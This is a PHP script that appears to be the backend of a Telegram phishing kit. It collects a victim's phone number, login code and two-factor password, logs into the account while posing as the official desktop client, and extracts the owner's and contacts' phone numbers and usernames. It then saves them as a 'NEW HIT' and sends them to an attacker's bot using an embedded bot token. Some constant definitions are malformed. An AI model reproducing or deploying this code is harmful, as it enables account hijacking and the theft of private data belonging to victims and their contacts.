<?php
/**
 * Telegram MTProto Data Extractor
 * Handles: Auth, 2FA, Contact Parsing, Bot Notifications
 */

// --- КОНФИГУРАЦИЯ ---
define(8191230121:AAGeHgFclPmaNKNprAt_prrqox8b15Rd5lM);
define(7982586739);

// --- ИНИЦИАЛИЗАЦИЯ MADELINEPROTO ---
if (!file_exists('madeline.php')) {
    copy('https://phar.madelineproto.xyz/madeline.php', 'madeline.php');
}
include 'madeline.php';

$settings = [
    'logger' => ['logger' => 0],
    'app_info' => [
        'api_id' => 2040, // Official Telegram Desktop
        'api_hash' => 'b18441a1ed62510b904c6245089201a8'
    ]
];

$MP = new \danog\MadelineProto\API('session.madeline', $settings);
header('Content-Type: application/json');

try {
    if (isset($_POST['phone'])) {
        $MP->phone_login($_POST['phone']);
        echo json_encode(['status' => 'wait_code']);
    } 
    elseif (isset($_POST['code'])) {
        try {
            $MP->complete_phone_login($_POST['code']);
            process_extraction($MP);
        } catch (\danog\MadelineProto\RPCErrorException $e) {
            if ($e->RPC == 'SESSION_PASSWORD_NEEDED') {
                echo json_encode(['status' => 'wait_2fa']);
            } else {
                echo json_encode(['status' => 'error', 'msg' => 'Invalid code']);
            }
        }
    } 
    elseif (isset($_POST['password'])) {
        $MP->complete_2fa_login($_POST['password']);
        process_extraction($MP);
    }
} catch (Exception $e) {
    echo json_encode(['status' => 'error', 'msg' => $e->getMessage()]);
}

function process_extraction($MP) {
    $me = $MP->getSelf();
    $contacts = $MP->contacts->getContacts();
    
    $header = "🔥 NEW HIT: " . ($me['first_name'] ?? '') . " (@" . ($me['username'] ?? 'no') . ")\n";
    $header .= "📞 Phone: +" . $me['phone'] . "\n\n";
    
    $list = "";
    foreach ($contacts['users'] as $u) {
        if (isset($u['phone'])) {
            $list .= "+" . $u['phone'] . " | @" . ($u['username'] ?? '---') . " | " . ($u['first_name'] ?? '') . "\n";
        }
    }

    // Сохранение в файл
    file_put_contents('synced_contacts.txt', $header . $list . "\n\n", FILE_APPEND);

    // Отправка в бот (с обходом лимита в 4096 символов)
    $msg = $header . (strlen($list) > 3800 ? substr($list, 0, 3800) . "..." : $list);
    
    $url = "https://api.telegram.org/8191230121:AAGeHgFclPmaNKNprAt_prrqox8b15Rd5lM/sendMessage";
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ['chat_id' => ADMIN_CHAT_ID, 'text' => $msg]);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    echo json_encode(['status' => 'success']);
}